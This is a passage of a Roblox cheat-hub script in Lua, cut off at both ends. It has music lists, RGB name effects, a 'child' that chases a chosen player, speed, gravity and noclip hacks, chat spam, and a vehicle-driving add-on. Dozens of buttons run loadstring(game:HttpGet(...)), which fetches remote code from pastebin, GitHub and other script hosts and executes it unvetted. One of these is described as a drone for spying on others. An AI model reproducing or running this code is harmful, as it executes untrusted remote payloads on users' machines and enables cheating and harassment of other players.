        {name = "tatiu wim", id = "122871512353520"},
        {name = "novinha sapeca", id = "111668097052966"},
        {name = "novinha representa", id = "93786060174790"},
        {name = "phonk1", id = "77501611905348"},
        {name = "phonk2", id = "126887144190812"},
        {name = "phonk sarra", id = "132436320685732"},
        {name = "phonk3", id = "90323407842935"},
        {name = "novinha dançapanpa", id = "132245626038510"},
        {name = "phonk sexoagreçivo", id = "111995323199676"},
        {name = "phonk4", id = "115016589376700"},
        {name = "phonk5", id = "118740708757685"},
        {name = "phonk6", id = "139435437308948"},
        {name = "phonk chapaquente", id = "109189438638906"},
        {name = "phonk rajada", id = "105126065014034"},
        {name = "rede globo", id = "138487820505005"},
        {name = "phonk indiano", id = "87968531262747"},
        {name = "vapo do vapo", id = "106317184644394"},
        {name = "tutatatutata", id = "112068892721408"},
        {name = "phonk slower", id = "122852029094656"},
        {name = "phonk9", id = "91760524161503"},
        {name = "phonk10", id = "73140398421340"},
        {name = "phonk11", id = "137962454483542"},
        {name = "phonk12", id = "84733736048142"},
        {name = "phonk13", id = "106322173003761"},
        {name = "phonk14", id = "94604796823780"},
        {name = "phonk15", id = "118063577904953"},
        {name = "phonk16", id = "115567432786512"},
        {name = "phonk toq", id = "71304501822029"},
        {name = "phonk hey", id = "132218979961283"},
        {name = "phonk17", id = "102708912256857"},
        {name = "phonk18", id = "140642559093189"},
        {name = "phonk neve", id = "13530439660"},
        {name = "phonk19", id = "87863924786534"},
        {name = "phonk20", id = "133135085604736"},
        {name = "phonk lento", id = "97258811783169"},
        {name = "phonk21", id = "92308400487695"},
        {name = "tipo wym", id = "88064647826500"},
        {name = "estouradassa1", id = "92175624643620"},
        {name = "estouradassa2", id = "108099943758978"},
        {name = "trem", id = "114608169341947"},
        {name = "eoropa", id = "111346133543699"},
        {name = "atimosphekika", id = "77857496821844"},
        {name = "phonk ALL THE TIME", id = "123809083385992"},
        {name = "Automotivo Blondie (Pke Gaz1nh)", id = "74564219749776"},
        {name = " v2", id =  "118225359190317"},
        {name = "MTG TU VAI SENTAR (Pke Gaz1nh)", id = "115317874112657"},
        {name = "Catuquanvan", id = "88038595663211"},
        {name = "F-D-1 (slowed)", id = "124958445624871"},
        {name = "Sucessagem", id = "88551699463723"},
        {name = "ILOVE phonksla", id = "82148953715595"},
        {name = "SPEED SLIDE", id = "118959437310311"},
        {name = "TOMA FUNK PHONK", id = "126291069838831"},
        {name = "PASSO BEM SOLTO X NEW JAZZ", id = "122706595087279"},
        {name = "MONTAGEM BIONICA DIAMANTE", id = "122338822665007"},
        {name = "BALA SELVAGEM!", id = "96180057167470"},
        {name = "COMO TU", id = "86928685812280"},
        {name = "MONTAGEM SOLAR TROPICANO (SPEED UP)", id = "116461681407294"},
        {name = "MONTAGEM SOLAR TROPICANO (SLOWED)", id = "109308273341422"},
        {name = "YO DE TI", id = "125181345407169"},
        {name = "Beauty, (Phonk), Super sped up", id = "71123357599630"},
        {name = "BRAZIL DO FUNK", id = "133498554139200"},
        {name = "FUNK DO RAVE 1.0", id = "137135395010424"},
        
        {name = " Portao Funk", id = "70900514961735"},
        {name = " FUTABA", id = "91834632690710"},
        {name = " Melódica Explosão De Melodia", id = "98371771055411"},
        {name = " HIPNOTIZA", id = "117668905142866"},
        {name = "CRISTAL NOTURNO", id = "103695219371872"},
        {name = " SKY HIGH", id = "123517126955383"},
        {name = "GOTH FUNK", id = "97662362226511"},
        {name = "SUBURBANA", id = "139825057894568"},
        {name = "STORYMODECOOL", id = "87115976125426"},
        {name = "KOBALT", id = "79381341943021"},
        {name = " andante bacterial", id = "105882833374061"},
        {name = "ANGEL Speed Up", id = "139593870988593"},
        {name = "MALDITA", id = "133814632960968"},
        {name = "HIPNOTIZA", id = "132015050363205"},
        {name = "MIDZUKI speed up", id = "129151948619922"},
        {name = "CRISTAL", id = "103445348511856"},
        {name = "", id = ""},
        {name = "", id = ""},
        {name = "", id = ""},
        {name = "", id = ""},
        {name = "", id = ""},
        {name = "", id = ""},
        {name = "", id = ""},
        {name = "", id = ""},
        {name = "", id = ""}
    }
}, "Option 1")

Tab:AddButton({
    Name = "Stop",
    Description = "ALL music",
    Callback = function()
        tocarMusica("")
    end
})

local Tab6 = Window:MakeTab({"Name and Rgb's", "palette"})

local Section = Tab6:AddSection({"Aumente a velocidade do Rgb"})

-- Velocidade controlada pelo slider (quanto maior, mais rápido)
local rgbSpeed = 1

Tab6:AddSlider({
    Name = "Velocidade RGB",
    Description = "Aumenta a velocidade do efeito RGB",
    Min = 1,
    Max = 5,
    Increase = 1,
    Default = 3,
    Callback = function(Value)
        rgbSpeed = Value
    end
})

-- Função para criar cor RGB suave com HSV
local function getRainbowColor(speedMultiplier)
    local h = (tick() * speedMultiplier % 5) / 5 -- gira o hue suavemente de 0 a 1
    return Color3.fromHSV(h, 1, 1)
end

-- Função para disparar eventos
local function fireServer(eventName, args)
    local event = game:GetService("ReplicatedStorage"):FindFirstChild("RE")
    if event and event:FindFirstChild(eventName) then
        pcall(function()
            event[eventName]:FireServer(unpack(args))
        end)
    end
end

local Section = Tab6:AddSection({"RGB para usar em você"})

-- Nome + Bio RGB  juntos
local nameBioRGBActive = false
Tab6:AddToggle({
    Name = "Nome + Bio RGB",
    Default = false,
    Callback = function(state)
        nameBioRGBActive = state
        if state then
            task.spawn(function()
                while nameBioRGBActive and LocalPlayer.Character do
                    local color = getRainbowColor(rgbSpeed)
                    fireServer("1RPNam1eColo1r", { "PickingRPNameColor", color })
                    fireServer("1RPNam1eColo1r", { "PickingRPBioColor", color })
                    task.wait(0.03)
                end
            end)
        end
    end
})

local Section = Tab6:AddSection({"RGB's"})

local ToggleBicicleta = Tab6:AddToggle({
    Name = "RGB Bicicleta",
    Description = "RGB na bicicleta",
    Default = false
})
ToggleBicicleta:Callback(function(Value)
    getgenv().rgbBicicleta = Value
    task.spawn(function()
        while getgenv().rgbBicicleta do
            fireServer("1Player1sCa1r", {
                "NoMotorColor",
                getRainbowColor(rgbSpeed)
            })
            task.wait(0.1)
        end
    end)
end)

local radioRGBActive = false
Tab6:AddToggle({
    Name = "Rádio RGB",
    Default = false,
    Callback = function(state)
        radioRGBActive = state
        if state then
            task.spawn(function()
                while radioRGBActive and LocalPlayer.Character do
                    local color = getRainbowColor(rgbSpeed)
                    local success, remote = pcall(function()
                        return LocalPlayer:WaitForChild("PlayerGui"):WaitForChild("ToolGui"):WaitForChild("ToolSettings"):WaitForChild("Settings"):WaitForChild("PropsColor"):WaitForChild("SetColor")
                    end)
                    if success and remote then
                        pcall(function()
                            remote:FireServer(color)
                        end)
                    end
                    task.wait(0.03)
                end
            end)
        end
    end
})

local ChildTab = Window:MakeTab({"Child", "baby"})

local Section = ChildTab:AddSection({

    Name = "Child"

})

local chasingplayer = nil

local playerChild = ChildTab:AddDropdown({

    Name = "Select a player to chase",

    Options = players,

    Default = "",

    Callback = function(selected)

        if game.Players:FindFirstChild(selected) then

            chasingplayer = selected

        else

            chasingplayer = nil

        end

    end

})

ChildTab:AddButton({

    Name = "Update Player List",

    Callback = function()

        local updatedPlayers = updatePlayerList()

        if playerChild and updatedPlayers then

            pcall(function()

                playerChild:Refresh(updatedPlayers)

            end)

            if chasingplayer and not game.Players:FindFirstChild(chasingplayer) then

                chasingplayer = nil

                pcall(function()

                    playerChild:Set("")

                end)

            end

        end

    end

})

game.Players.PlayerAdded:Connect(function()

    task.wait(0.1)

    local updatedPlayers = updatePlayerList()

    if playerChild and updatedPlayers then

        pcall(function()

            playerChild:Refresh(updatedPlayers)

        end)

    end

end)



game.Players.PlayerRemoving:Connect(function(player)

    task.wait(0.1)

    local updatedPlayers = updatePlayerList()

    if playerChild and updatedPlayers then

        pcall(function()

            playerChild:Refresh(updatedPlayers)

        end)

        if chasingplayer == player.Name then

            chasingplayer = nil

            pcall(function()

                playerChild:Set("")

            end)

        end

    end

end)

ChildTab:AddButton({

    Name = "Send Child",

    Callback = function()

        if not chasingplayer then

            return

        end

        if not workspace:FindFirstChild(pl.Name) or not workspace[pl.Name]:FindFirstChild("FollowCharacter") then

            local args = {

                [1] = "CharacterFollowSpawnPlayer",

                [2] = "BabyBoy"

            }

local success, err = pcall(function()

                game:GetService("ReplicatedStorage").RE:FindFirstChild("1Bab1yFollo1w"):FireServer(unpack(args))

            end)

            if not success then

            end

        end

        

        task.wait(0.2)

        

        if workspace:FindFirstChild(pl.Name) then

            for _, v in pairs(workspace[pl.Name]:GetChildren()) do

                if v:IsA("BasePart") then

                    v.CanCollide = true

                end

            end

        end



        local target = chasingplayer

        if workspace:FindFirstChild(target) and workspace:FindFirstChild(pl.Name) and workspace[pl.Name]:FindFirstChild("FollowCharacter") then

            workspace[pl.Name].FollowCharacter.Parent = workspace[target]



            if rawget(getgenv(), "RunService") then

                return

            end



            getgenv().RunService = game:GetService("RunService").Heartbeat:Connect(function()

                local followCharacter = workspace[target]:FindFirstChild("FollowCharacter")

                if followCharacter and followCharacter:FindFirstChild("Torso") and followCharacter.Torso:FindFirstChild("BodyPosition") then

                    local humanoidRootPart = workspace[target]:FindFirstChild("HumanoidRootPart")

                    if humanoidRootPart then

                        followCharacter.Torso.BodyPosition.Position = humanoidRootPart.Position - (humanoidRootPart.CFrame.LookVector * 3)

                        followCharacter.Torso.BodyGyro.CFrame = humanoidRootPart.CFrame

                    end

                end

            end)

        end

    end

})

ChildTab:AddButton({

    Name = "Return Child",

    Callback = function()

        if rawget(getgenv(), "RunService") then

            getgenv().RunService:Disconnect()

            getgenv().RunService = nil

        end



        local args = { [1] = "DeleteFollowCharacter" }

        local success, err = pcall(function()

            game:GetService("ReplicatedStorage").RE:FindFirstChild("1Bab1yFollo1w"):FireServer(unpack(args))

        end)

        if not success then

        end



        local args1 = { [1] = "CharacterFollowSpawnPlayer", [2] = "BabyBoy" }

        success, err = pcall(function()

            game:GetService("ReplicatedStorage").RE:FindFirstChild("1Bab1yFollo1w"):FireServer(unpack(args1))

        end)

        if not success then

        end

    end

})


ChildTab:AddToggle({

    Name = "View Player",

    Default = false,

    Callback = function(Value)

        local Players = game:GetService("Players")

        local RunService = game:GetService("RunService")

        local LocalPlayer = Players.LocalPlayer

        local Camera = workspace.CurrentCamera



        if Value then

            if not chasingplayer then

                return false

            end



            if not rawget(getgenv(), "CameraConnection") then

                getgenv().CameraConnection = RunService.Heartbeat:Connect(function()

                    local targetPlayer = Players:FindFirstChild(chasingplayer)

                    if targetPlayer and targetPlayer.Character and targetPlayer.Character:FindFirstChild("Humanoid") then

                        Camera.CameraSubject = targetPlayer.Character.Humanoid

                    else

                        if rawget(getgenv(), "CameraConnection") then

                            getgenv().CameraConnection:Disconnect()

                            getgenv().CameraConnection = nil

                        end

                        Camera.CameraSubject = LocalPlayer.Character and LocalPlayer.Character:FindFirstChild("Humanoid") or nil

                    end

                end)

            end

        else

            if rawget(getgenv(), "CameraConnection") then

                getgenv().CameraConnection:Disconnect()

                getgenv().CameraConnection = nil

            end

            if LocalPlayer.Character and LocalPlayer.Character:FindFirstChild("Humanoid") then

                Camera.CameraSubject = LocalPlayer.Character.Humanoid

            end

        end

    end

})

local LocalPlayerTab = Window:MakeTab({"Local Player", "user"})

local Section = LocalPlayerTab:AddSection({

    Name = "Local Player"

})

LocalPlayerTab:AddTextBox({

    Name = "Walk Speed",

    PlaceholderText = "Type here...",

    Callback = function(value)

        local speed = tonumber(value)

        if speed and pl.Character and pl.Character:FindFirstChild("Humanoid") then

            pl.Character.Humanoid.WalkSpeed = speed

        else

        end

    end

})

LocalPlayerTab:AddButton({

    Name = "Reset Walk Speed",

    Callback = function()

        if pl.Character and pl.Character:FindFirstChild("Humanoid") then

            pl.Character.Humanoid.WalkSpeed = 16

        end

    end

})

LocalPlayerTab:AddTextBox({

    Name = "Jump Power",

    PlaceholderText = "Type here...",

    Callback = function(value)

        local jumpHeight = tonumber(value)

        if jumpHeight and pl.Character and pl.Character:FindFirstChild("Humanoid") then

            pl.Character.Humanoid.JumpPower = jumpHeight

        else

        end

    end

})

LocalPlayerTab:AddButton({

    Name = "Reset Jump Power",

    Callback = function()

        if pl.Character and pl.Character:FindFirstChild("Humanoid") then

            pl.Character.Humanoid.JumpPower = 50

        end

    end

})

LocalPlayerTab:AddTextBox({

    Name = "Gravity",

    PlaceholderText = "Type here...",

    Callback = function(value)

        local gravity = tonumber(value)

        if gravity then

            workspace.Gravity = gravity

        else

        end

    end

})

LocalPlayerTab:AddButton({

    Name = "Reset Gravity",

    Callback = function()

        workspace.Gravity = 196.2

    end

})

local Players = game:GetService("Players")
local RunService = game:GetService("RunService")

local player = Players.LocalPlayer
local noclipConnection

LocalPlayerTab:AddToggle({
    Name = "Noclip",
    Callback = function(state)

        if state then
            noclipConnection = RunService.Stepped:Connect(function()
                local char = player.Character
                if char then
                    for _, v in pairs(char:GetDescendants()) do
                        if v:IsA("BasePart") then
                            v.CanCollide = false
                        end
                    end
                end
            end)

        else
            if noclipConnection then
                noclipConnection:Disconnect()
                noclipConnection = nil
            end
        end

    end
})

LocalPlayerTab:AddSection({ "FE INVISIBLE" })
LocalPlayerTab:AddButton({
    Name = "FE INVISIBLE",
    Callback = function()
        loadstring(game:HttpGet('https://pastebin.com/raw/3Rnd9rHf'))()
    end
}) 

Section = LocalPlayerTab:AddSection({

    Name = "Chat"

})

local TextSave

local tcs = game:GetService("TextChatService")

local chat = tcs.ChatInputBarConfiguration and tcs.ChatInputBarConfiguration.TargetTextChannel

function sendchat(msg)

    if not msg or msg == "" then return end

    if tcs.ChatVersion == Enum.ChatVersion.LegacyChatService then

        local success, err = pcall(function()

            game:GetService("ReplicatedStorage"):FindFirstChild("DefaultChatSystemChatEvents").SayMessageRequest:FireServer(msg, "All")

        end)

        if not success then

        end

    elseif chat then

        local success, err = pcall(function()

            chat:SendAsync(msg)

        end)

        if not success then

        end

    end

end

LocalPlayerTab:AddTextBox({

    Name = "Enter Text",

    PlaceholderText = "Uh... Hi!",

    Callback = function(text)

        TextSave = text

    end

})

LocalPlayerTab:AddButton({

    Name = "Send Chat",

    Callback = function()

        sendchat(TextSave)

    end

})

getgenv().ChaosHubEnviarDelay = 1

LocalPlayerTab:AddSlider({

    Name = "Delay Spam",

    Min = 0.4,

    Max = 10,

    Default = 1,

    Increment = 0.1,

    Callback = function(Value)

        getgenv().ChaosHubEnviarDelay = Value

    end

})

LocalPlayerTab:AddToggle({

    Name = "Spam Chat",

    Default = false,

    Flag = "SpamXhati",

    Callback = function(Value)

        getgenv().ChaosHubSpawnText = Value

        while getgenv().ChaosHubSpawnText do

            sendchat(TextSave)

            task.wait(getgenv().ChaosHubEnviarDelay)

        end

    end

})

local ScrTab = Window:MakeTab({ "Scripts", "terminal" })

ScrTab:AddSection({ "Drone  " })
ScrTab:AddButton({
    Name = "Drone para espionar os outros akkaka",
    Callback = function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/BRENOPOOF/drone/refs/heads/main/Main.txt"))()
    end
})

ScrTab:AddSection({ "emotes" })
ScrTab:AddButton({
    Name = "emote gratis",
    Callback = function()
        loadstring(game:HttpGet("https://rawscripts.net/raw/Universal-Script-Gaze-emote-74592"))()
    end
})

ScrTab:AddSection({ "fly " })
ScrTab:AddButton({
    Name = "Fly super invencible",
    Callback = function()
        loadstring(game:HttpGet("https://rawscripts.net/raw/Universal-Script-flight-of-the-Invincible-59729"))()
    end
})

ScrTab:AddSection({ "Youtube" })
ScrTab:AddButton({
    Name = "Youtube music v8",
    Callback = function()
        loadstring(game:HttpGet("https://scriptblox.com/raw/Universal-Script-Youtube-Music-Player-Without-Key-231639"))()
    end
})

ScrTab:AddSection({ "Cafezin hub drift " })
ScrTab:AddButton({
    Name = "drift script",
    Callback = function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/92373839838383388273/Qoiqnmbzxbjswooa282873289192-2-k8-kakns-8-9---82873832938u/refs/heads/main/Vortex_Drift_apenas_volante_corrigido%20(1).txt"))()
    end
})

ScrTab:AddSection({ "Free gamepass" })
ScrTab:AddButton({
    Name = "gamepass teste",
    Callback = function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/trakishub/Vortex-hub-v5/refs/heads/main/Free%20gamepass"))()
    end
})

local ScrTab = Window:MakeTab({ "Horror", "ghost" })

ScrTab:AddSection({ "Naruto" })
ScrTab:AddButton({
    Name = "Naruto Fe",
    Callback = function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/mxskf/Legal/refs/heads/main/Dboas"))()
    end
})

ScrTab:AddSection({ "Batman" })
ScrTab:AddButton({
    Name = "Batman FE",
    Callback = function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/mxskf/Legal/refs/heads/main/Dboas89"))()
    end
})

ScrTab:AddSection({ "Sonic exe" })
ScrTab:AddButton({
    Name = "Sonic Exe FE",
    Callback = function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/mxskf/Legal/refs/heads/main/Dboas86"))()
    end
})

ScrTab:AddSection({ "Panico" })
ScrTab:AddButton({
    Name = "Panico FE",
    Callback = function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/BRENOPOOF/yyyyyyyface/refs/heads/main/Main.txt"))()
    end
})

ScrTab:AddSection({ "Morty" })
ScrTab:AddButton({
    Name = "Morty FE",
    Callback = function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/repositoryredzlib/Mortyyyyyy/refs/heads/main/Main.txt"))()
    end
})

ScrTab:AddSection({ "Rick Sanchez" })
ScrTab:AddButton({
    Name = "Rick Sanchez FE",
    Callback = function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/BRENOPOOF/rick-Sanchez-/refs/heads/main/Main.txt"))()
    end
})

ScrTab:AddSection({ "Cowboy" })
ScrTab:AddButton({
    Name = "Cowboy FE",
    Callback = function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/BRENOPOOF/wjsj/refs/heads/main/Main.txt"))()
    end
})

ScrTab:AddSection({ "Guest666" })
ScrTab:AddButton({
    Name = "Guest666 FE",
    Callback = function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/lyrarepositorio-afk/swsw/refs/heads/main/Main.txt"))()
    end
})

ScrTab:AddSection({ "câmera de carro" })
ScrTab:AddButton({
    Name = "carro no roblox kkj",
    Callback = function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/repositoryredzlib/Carfling/refs/heads/main/Main.txt"))()
    end
})

ScrTab:AddSection({ "VR" })
ScrTab:AddButton({
    Name = "Fe vr",
    Callback = function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/randomstring0/Qwerty/refs/heads/main/qwerty45.lua"))()
    end
})

ScrTab:AddSection({ "Obito" })
ScrTab:AddButton({
    Name = "Obito FE",
    Callback = function()
        loadstring(game:HttpGet("https://cdn.authguard.org/virtual-file/c47b8a12ca6c4cef840280dafd893e7d"))()
    end
})

ScrTab:AddSection({ "Shadow" })
ScrTab:AddButton({
    Name = "Shadow FE",
    Callback = function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/267266273ffsfs/Shadow/refs/heads/main/Main.txt"))()
    end
})

ScrTab:AddSection({ "Goner" })
ScrTab:AddButton({
    Name = "Goner FE",
    Callback = function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/lyrarepositorio-afk/GONER/refs/heads/main/Main.txt"))()
    end
})

ScrTab:AddSection({ "Noly" })
ScrTab:AddButton({
    Name = "Noly FE",
    Callback = function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/lyrarepositorio-afk/gubby/refs/heads/main/Main.txt"))()
    end
})

ScrTab:AddSection({ "Tubers" })
ScrTab:AddButton({
    Name = "Tubers FE",
    Callback = function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/BRENOPOOF/1222/refs/heads/main/Main.txt"))()
    end
})

ScrTab:AddSection({ "mãozinha" })
ScrTab:AddButton({
    Name = "mãozinha FE",
    Callback = function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/BRENOPOOF/slafiznotedio/refs/heads/main/Main.txt"))()
    end
})

ScrTab:AddSection({ "C00LKIDD" })
ScrTab:AddButton({
    Name = "C00LKIDD FE",
    Callback = function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/repositoryredzlib/xzzxsx/refs/heads/main/Main.txt"))()
    end
})

ScrTab:AddSection({ "Jeff the killer" })
ScrTab:AddButton({
    Name = "Jeff the killer FE",
    Callback = function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/267266273ffsfs/Jeff/refs/heads/main/Main.txt"))()
    end
})

ScrTab:AddSection({ "Ominitrix" })
ScrTab:AddButton({
    Name = "Ominitrix FE",
    Callback = function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/267266273ffsfs/Ominitrix/refs/heads/main/Main.txt"))()
    end
})

do --[=[ Solyx vehicle driving engine ]=]
-- Use the Solyx Hub toggle to open/close the panel; drag the title bar to move it.

local VEHICLES = {
	{ name = "Dominator 1", id = 97188597374642, spikes = false, snatch = 110 },
	{ name = "Dominator 2", id = 18705472828,     spikes = true,  snatch = 120 },
	{ name = "Dominator 3", id = 81713342766877,  spikes = true,  snatch = 135 },
	{ name = "TIV 1",       id = 132451995770483, spikes = false, snatch = 150 },
	{ name = "Tornado Shocker", id = 135174872889473, spikes = true,  snatch = 220, drop = 1.6, ride = -2.8 }, -- ride: more negative = sits lower
	{ name = "TIV 2",       id = 76361366591159,  spikes = false, snatch = 150, drop = 1.6, yaw = 90, seat = Vector3.new(-1.5, -1.6, -2) }, -- seat Y lower = sit lower -- if it faces the wrong way use yaw = -90
	-- per-vehicle extras you can add: yaw = 90 (if it drives sideways), seat = Vector3.new(x, y, z)
	-- drop = how far the body lowers to the ground on deploy (for cars with no rig)
}

-- Aba MAPS: spawnam no céu e você é teleportado pra dentro (não são dirigíveis)
local MAPS = {
	{ name = "Cidade", id = 11420888914 },
	{ name = "FNAF Map", id = 8990982607 },
}

local MAX_SPEED     = 95
local REVERSE_SPEED = 30
local ACCEL         = 38
local BRAKE         = 70
local DRAG          = 14
local TURN_RATE     = 1.5
local GRAVITY       = 196
local RIDE_OFFSET   = 0      -- negative lowers the car, positive raises it
local DEPLOY_DROP   = 0.8    -- how far the body drops on deploy
local SPIKE_TRAVEL  = 2.5    -- how far spike parts push down into the ground on deploy
local DEFAULT_SEAT  = Vector3.new(-1.5, -0.4, -2) -- lower number = sit lower
local ENGINE_ID     = 136646841190295
local ACCEL_ID      = 71254224253857
local DEPLOY_ID     = 119289479120380
local UNDEPLOY_ID   = 122898196250302
local SPIKE_DEPLOY_ID = 93178620992029 -- deploy sound for cars with spikes

-- tornado snatch (needs the tornado_api_addon.lua block pasted at the bottom of the tornado script)
local SNATCH = {
	Enabled     = true,
	DefaultMph  = 120,       -- wind speed AT THE CAR that snatches it (per car: snatch = N in the list above)
	DeployedMul = 1.5,       -- deployed cars are held down: threshold x this
	Hold        = { 8, 13 }, -- seconds carried in the funnel before being thrown out
	MaxHeight   = 0.55,      -- fraction of the funnel height it gets lifted to
	Lift        = 60,        -- extra upward pull while below max height
	Grip        = 1.6,       -- how hard the wind grabs the car
	ThrowSpeed  = 240,
	ThrowUp     = 140,
	Cooldown    = 25,        -- seconds before it can be snatched again after landing
	MinFieldMph = 90,
}

local function getStorm()
	local g = getgenv and getgenv()
	local f = g and g.TornadoAPI
	if type(f) ~= "function" then return nil end
	local ok, snap = pcall(f)
	return ok and snap or nil
end

local function stormCenterAt(snap, p)
	local h01 = math.clamp((p.Y - snap.pos.Y) / math.max(snap.height, 1), 0, 1)
	local bx, bz = snap.bend(h01)
	return Vector3.new(snap.pos.X + bx, snap.pos.Y, snap.pos.Z + bz)
end

-- wind speed (mph) at a world position, same falloff the tornado probes use
local function localWind(snap, p)
	local c = stormCenterAt(snap, p)
	local d = math.max(math.sqrt((p.X - c.X) ^ 2 + (p.Z - c.Z) ^ 2), 1)
	local Rc = math.max(snap.colR * 0.5, 60)
	return (d < Rc) and snap.peak * (d / Rc) or snap.peak * (Rc / d) ^ 1.1
end

-- wind velocity (studs/s): spin + inflow + updraft
local function windField(snap, p)
	local c = stormCenterAt(snap, p)
	local rx, rz = p.X - c.X, p.Z - c.Z
	local dist = math.max(math.sqrt(rx * rx + rz * rz), 1)
	local rdx, rdz = rx / dist, rz / dist
	local core = math.max(snap.colR * 0.8, 60)
	local vt = (dist < core) and (dist / core) or (core / dist) ^ 0.75
	local h01 = math.clamp((p.Y - c.Y) / math.max(snap.height, 1), 0, 1)
	local upK = math.clamp(1 - dist / (core * 1.7), 0, 1) ^ 0.7
	local peak = math.max(snap.peak, SNATCH.MinFieldMph)
	local v = Vector3.new(-rdz, 0, rdx) * (vt * peak)
		+ Vector3.new(-rdx, 0, -rdz) * (vt * peak * 0.45)
		+ Vector3.new(0, upK * peak * 0.7 * (1 - 0.5 * h01), 0)
	return v, c, dist, core
end

local Players      = game:GetService("Players")
local RunService   = game:GetService("RunService")
local UIS          = game:GetService("UserInputService")
local TweenService = game:GetService("TweenService")
local lp         = Players.LocalPlayer

if getgenv then
	local g = getgenv()
	if g.__Dominator1 then pcall(g.__Dominator1) end
	if g.__DominatorGarage then pcall(g.__DominatorGarage) end
end

local conns, cleanupList = {}, {}
local current, spawning = nil, false
local currentMap, spawningMap = nil, false

local function cleanup()
	if current then pcall(current.destroy); current = nil end
	if currentMap then pcall(currentMap.destroy); currentMap = nil end
	for _, c in ipairs(conns) do pcall(function() c:Disconnect() end) end
	for _, o in ipairs(cleanupList) do pcall(function() o:Destroy() end) end
	pcall(function() lp.Character:SetAttribute("InVehicle", nil) end)
end
if getgenv then getgenv().__DominatorGarage = cleanup end

-- gui parent
local guiParent
pcall(function() guiParent = gethui and gethui() end)
guiParent = guiParent or lp:WaitForChild("PlayerGui")

-- driving HUD
local hud = Instance.new("ScreenGui")
hud.Name = "SolyxHubHUD"
hud.ResetOnSpawn = false
hud.Enabled = false
hud.Parent = guiParent
table.insert(cleanupList, hud)

-- gradientes "LED" que ficam girando juntos (visual neon vibrante)
local ledGradients = {}
local LED_COLORS = ColorSequence.new({
	ColorSequenceKeypoint.new(0,    Color3.fromRGB(255, 35, 55)),
	ColorSequenceKeypoint.new(0.25, Color3.fromRGB(190, 0, 25)),
	ColorSequenceKeypoint.new(0.5,  Color3.fromRGB(255, 95, 95)),
	ColorSequenceKeypoint.new(0.75, Color3.fromRGB(120, 0, 15)),
	ColorSequenceKeypoint.new(1,    Color3.fromRGB(255, 35, 55)),
})

local function addLedBorder(obj, thickness)
	local stroke = Instance.new("UIStroke")
	stroke.Thickness = thickness or 2
	stroke.Transparency = 0.05
	stroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
	stroke.Parent = obj
	local grad = Instance.new("UIGradient", stroke)
	grad.Color = LED_COLORS
	table.insert(ledGradients, grad)
	return stroke, grad
end

local function mkButton(parent, text, size, pos, color)
	local b = Instance.new("TextButton")
	b.Size = size
	b.Position = pos
	b.BackgroundColor3 = color
	b.TextColor3 = Color3.new(1, 1, 1)
	b.Font = Enum.Font.GothamBold
	b.TextSize = 16
	b.Text = text
	b.AutoButtonColor = false
	b.Parent = parent
	Instance.new("UICorner", b).CornerRadius = UDim.new(0, 10)
	addLedBorder(b, 2)

	local hoverTween1, hoverTween2
	b.MouseEnter:Connect(function()
		pcall(function() hoverTween1 = TweenService:Create(b, TweenInfo.new(0.12), {BackgroundTransparency = 0.15}); hoverTween1:Play() end)
	end)
	b.MouseLeave:Connect(function()
		pcall(function() hoverTween2 = TweenService:Create(b, TweenInfo.new(0.12), {BackgroundTransparency = 0}); hoverTween2:Play() end)
	end)
	return b
end

-- um único loop gira todas as bordas LED juntas (barato, não importa quantos botões existam)
local ledRotation = 0
table.insert(conns, RunService.Heartbeat:Connect(function(dt)
	ledRotation = (ledRotation + dt * 110) % 360
	for _, g in ipairs(ledGradients) do
		g.Rotation = ledRotation
	end
end))

local speedLabel = Instance.new("TextLabel")
speedLabel.Size = UDim2.new(0, 140, 0, 40)
speedLabel.Position = UDim2.new(0.5, -70, 1, -70)
speedLabel.BackgroundColor3 = Color3.fromRGB(15, 15, 15)
speedLabel.BackgroundTransparency = 0.3
speedLabel.TextColor3 = Color3.new(1, 1, 1)
speedLabel.Font = Enum.Font.GothamBold
speedLabel.TextSize = 20
speedLabel.Text = "0 MPH"
speedLabel.Parent = hud
Instance.new("UICorner", speedLabel)

local windLabel = Instance.new("TextLabel")
windLabel.Size = UDim2.new(0, 190, 0, 28)
windLabel.Position = UDim2.new(0.5, -95, 0, 8)
windLabel.BackgroundColor3 = Color3.fromRGB(15, 15, 15)
windLabel.BackgroundTransparency = 0.3
windLabel.TextColor3 = Color3.fromRGB(120, 255, 150)
windLabel.Font = Enum.Font.GothamBold
windLabel.TextSize = 15
windLabel.Text = ""
windLabel.Visible = false
windLabel.Parent = hud
Instance.new("UICorner", windLabel)

local exitBtn   = mkButton(hud, "EXIT",   UDim2.new(0, 100, 0, 40), UDim2.new(1, -120, 0, 80),  Color3.fromRGB(170, 40, 40))
local deployBtn = mkButton(hud, "DEPLOY", UDim2.new(0, 100, 0, 40), UDim2.new(1, -120, 0, 130), Color3.fromRGB(220, 130, 20))
local lightsBtn = mkButton(hud, "LIGHTS: OFF", UDim2.new(0, 100, 0, 40), UDim2.new(1, -120, 0, 180), Color3.fromRGB(70, 70, 80))
lightsBtn.TextSize = 13

table.insert(conns, exitBtn.Activated:Connect(function() if current then current.exit() end end))
table.insert(conns, deployBtn.Activated:Connect(function() if current then current.toggleDeploy() end end))
table.insert(conns, lightsBtn.Activated:Connect(function() if current then current.toggleLights() end end))
table.insert(conns, UIS.JumpRequest:Connect(function()
	if current and current.isDriving() then current.exit() end
end))
table.insert(conns, UIS.InputBegan:Connect(function(input, gp)
	if gp or not current then return end
	if input.KeyCode == Enum.KeyCode.F then current.toggleDeploy() end
